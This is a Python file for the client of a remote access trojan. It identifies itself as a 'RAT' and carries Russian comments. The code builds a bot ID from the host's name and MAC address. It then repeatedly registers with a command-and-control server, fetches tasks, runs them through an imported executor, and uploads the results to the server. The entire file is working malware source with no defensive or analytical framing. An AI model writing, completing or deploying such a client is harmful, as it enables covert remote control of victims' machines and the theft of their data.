import requests
import time
import uuid
import socket
import sys
from executor import execute_command
import config

BOT_ID = f"{socket.gethostname()}_{uuid.getnode()}"

print(f"[*] RAT started. Bot ID: {BOT_ID}")
print(f"[*] Server: {config.SERVER_URL}")

def poll_tasks():
    while True:
        try:
            # регистрация
            requests.post(
                f"{config.SERVER_URL}/api/register",
                data={"bot_id": BOT_ID},
                timeout=10
            )
            
            # получение задач
            response = requests.get(
                f"{config.SERVER_URL}/api/tasks?bot_id={BOT_ID}",
                timeout=10
            )
            
            if response.status_code != 200:
                time.sleep(config.POLL_INTERVAL)
                continue
            
            tasks = response.json().get("tasks", [])
            
            for task in tasks:
                print(f"[*] Executing task {task['id']}: {task['command']}")
                
                try:
                    result_data, filename = execute_command(
                        task["command"],
                        task.get("args", "")
                    )
                    
                    # отправка результата
                    files = {"data": (filename, result_data)}
                    data = {
                        "task_id": task["id"],
                        "bot_id": BOT_ID,
                        "result_type": task["command"]
                    }
                    
                    requests.post(
                        f"{config.SERVER_URL}/api/results",
                        files=files,
                        data=data,
                        timeout=30
                    )
                    print(f"[+] Task {task['id']} completed")
                
                except Exception as e:
                    print(f"[-] Task {task['id']} failed: {e}")
            
            time.sleep(config.POLL_INTERVAL)
        
        except requests.exceptions.RequestException as e:
            print(f"[-] Connection error: {e}")
            time.sleep(config.POLL_INTERVAL * 2)
        
        except Exception as e:
            print(f"[-] Unexpected error: {e}")
            time.sleep(config.POLL_INTERVAL)

if __name__ == "__main__":
    try:
        poll_tasks()
    except KeyboardInterrupt:
        print("\n[*] RAT stopped")
        sys.exit(0)
